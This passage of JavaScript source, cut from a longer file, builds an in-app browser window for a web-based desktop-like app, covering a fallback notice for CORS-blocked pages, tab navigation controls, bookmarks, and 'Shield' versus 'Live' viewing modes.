      if (/^https?:/i.test(c.url)) ea.href = c.url; else ea.hidden = true;
      const art = document.createElement('article');
      art.className = 'br-article';
      art.replaceChildren(renderSafeMarkdown((c.title ? '# ' + c.title + '\n\n' : '') + (c.text || '(empty)'), {
        baseLinkUrl: /^https?:/i.test(c.url) ? c.url : '',
        onLink: href => navigateBrowserTab(tab, href, true),
      }));
      page.append(strip, art);
      view.replaceChildren(page);
      return;
    }

    const page = document.createElement('div');
    page.className = 'br-page';
    const box = document.createElement('div');
    box.className = 'hub-box';
    box.innerHTML = '<h3></h3><p class="dim xs-note"></p><div class="wasm-foot-btns"><button type="button" class="primary xs" id="br-fb-live">🌐 Open in Sandboxed Live Frame</button><a class="xs" id="br-fb-ext" target="_blank" rel="noopener noreferrer">↗ Open in Host Browser Tab</a><button type="button" class="ghost xs" id="br-fb-home">⌂ Start Page</button></div>';
    box.querySelector('h3').textContent = c.kind === 'cors_fallback' ? 'Cross-Origin Fetch Restricted by Target Server' : (c.title || 'Page Load Notice');
    box.querySelector('p').textContent = c.kind === 'cors_fallback'
      ? ('Target site (' + c.url + ') blocks direct static-browser CORS reading (' + c.reason + '). You can still open it in Sandboxed Live Frame or a new host tab.')
      : (c.message || 'Unable to load page.');
    const liveB = box.querySelector('#br-fb-live');
    if (c.kind === 'cors_fallback') liveB.onclick = () => navigateBrowserTab(tab, c.url, false, 'live');
    else liveB.hidden = true;
    const extA = box.querySelector('#br-fb-ext');
    const extUrl = c.url || c.fallbackUrl || '';
    if (/^https?:/i.test(extUrl)) extA.href = extUrl; else extA.hidden = true;
    box.querySelector('#br-fb-home').onclick = () => navigateBrowserTab(tab, 'jot://home', true);
    page.appendChild(box);
    view.replaceChildren(page);
  }

  function openBrowserWindow(initialUrl = 'jot://home') {
    const win = createOrFocusWindow({ id: 'browser', appId: 'browser', kind: 'native', title: 'jot Browser · Wasm Shield', icon: '🌐', w: 920, h: 610, x: 110, y: 20 });
    if (!win.bodyEl.dataset.wired) {
      win.bodyEl.dataset.wired = '1';
      win.bodyEl.innerHTML =
        '<div class="br-shell">' +
          '<div id="br-tabbar" class="br-tabbar"></div>' +
          '<div class="br-nav">' +
            '<button type="button" class="br-nav-btn ic-btn" id="br-back" title="Back">' + icUi('arrow-left', 13) + '</button>' +
            '<button type="button" class="br-nav-btn ic-btn" id="br-fwd" title="Forward">' + icUi('arrow-right', 13) + '</button>' +
            '<button type="button" class="br-nav-btn ic-btn" id="br-reload" title="Reload">' + icUi('refresh', 13) + '</button>' +
            '<button type="button" class="br-nav-btn ic-btn" id="br-home" title="Start Page">' + icUi('home', 13) + '</button>' +
            '<form id="br-addr-form" class="br-addr-form"><input id="br-url" class="br-addr" type="text" autocomplete="off" spellcheck="false" placeholder="https://… , jot://home , or search…"></form>' +
            '<button type="button" class="br-nav-btn ic-btn" id="br-bm-add" title="Toggle Bookmark">' + icUi('star', 13) + '</button>' +
            '<button type="button" class="br-nav-btn ic-btn on" id="br-mode-shield" title="Fast Wasm-Shielded Reader">' + icUi('shield-ok', 13) + '<span>Shield</span></button>' +
            '<button type="button" class="br-nav-btn ic-btn" id="br-mode-live" title="Sandboxed Live Frame">' + icUi('globe', 13) + '<span>Live</span></button>' +
            '<button type="button" class="br-shield-pill ic-btn" id="br-shield-pill" title="Open Wasm Shield Lab">' + icUi('shield-ok', 12) + '<span>Verified</span></button>' +
          '</div>' +
          '<div id="br-bmarks" class="br-bmarks"></div>' +
          '<div id="br-view" class="br-view"></div>' +
        '</div>';

      win.bodyEl.querySelector('#br-addr-form').onsubmit = ev => {
        ev.preventDefault();
        const t = activeBrowserTab() || createBrowserTab('jot://home');
        navigateBrowserTab(t, $('br-url').value, true);
      };
      win.bodyEl.querySelector('#br-back').onclick = () => {
        const t = activeBrowserTab();
        if (t && t.histIdx > 0) { t.histIdx--; navigateBrowserTab(t, t.history[t.histIdx], false); }
      };
      win.bodyEl.querySelector('#br-fwd').onclick = () => {
        const t = activeBrowserTab();
        if (t && t.histIdx < t.history.length - 1) { t.histIdx++; navigateBrowserTab(t, t.history[t.histIdx], false); }
      };
      win.bodyEl.querySelector('#br-reload').onclick = () => {
        const t = activeBrowserTab();
        if (t) navigateBrowserTab(t, t.url, false);
      };
      win.bodyEl.querySelector('#br-home').onclick = () => {
        const t = activeBrowserTab() || createBrowserTab('jot://home');
        navigateBrowserTab(t, 'jot://home', true);
      };
      win.bodyEl.querySelector('#br-mode-shield').onclick = () => {
        const t = activeBrowserTab();
        if (t) navigateBrowserTab(t, t.url, false, 'shield');
      };
      win.bodyEl.querySelector('#br-mode-live').onclick = () => {
        const t = activeBrowserTab();
        if (t) navigateBrowserTab(t, t.url, false, 'live');
      };
      win.bodyEl.querySelector('#br-shield-pill').onclick = () => {
        const t = activeBrowserTab() || createBrowserTab('jot://shield');
        navigateBrowserTab(t, 'jot://shield', true);
      };
      win.bodyEl.querySelector('#br-bm-add').onclick = () => {
        const t = activeBrowserTab();
        if (!t) return;
        const idx = browserBookmarks.findIndex(b => b.url === t.url);
        if (idx >= 0) { browserBookmarks.splice(idx, 1); notify('Removed bookmark', ''); }
        else { browserBookmarks.push({ title: (t.title || t.url).slice(0, 22), url: t.url, mode: t.mode }); notify('★ Bookmarked ' + t.title, 'ok'); }
        renderBrowserChrome();
        if (getLastVaultInfo().verified) saveVault(true).catch(() => {});
      };
    }
    if (!browserTabs.length) {
      const t = createBrowserTab(initialUrl);
      navigateBrowserTab(t, initialUrl, true);
    } else if (initialUrl && initialUrl !== 'jot://home') {
      const t = createBrowserTab(initialUrl);
      navigateBrowserTab(t, initialUrl, true);
    } else {
      renderBrowserWindow();
    }
    return win;
  }


    return {
      openBrowserWindow,
      ensureWebShield,
      exportState: () => ({ browserBookmarks, ytHistory, ytSaved }),
      importState: obj => {
        if (Array.isArray(obj.browserBookmarks) && obj.browserBookmarks.length) browserBookmarks = obj.browserBookmarks;
        if (Array.isArray(obj.ytHistory)) ytHistory = obj.ytHistory;
        if (Array.isArray(obj.ytSaved)) ytSaved = obj.ytSaved;
      },
    };
  }

  window.jotOsBrowser = { create };
})();
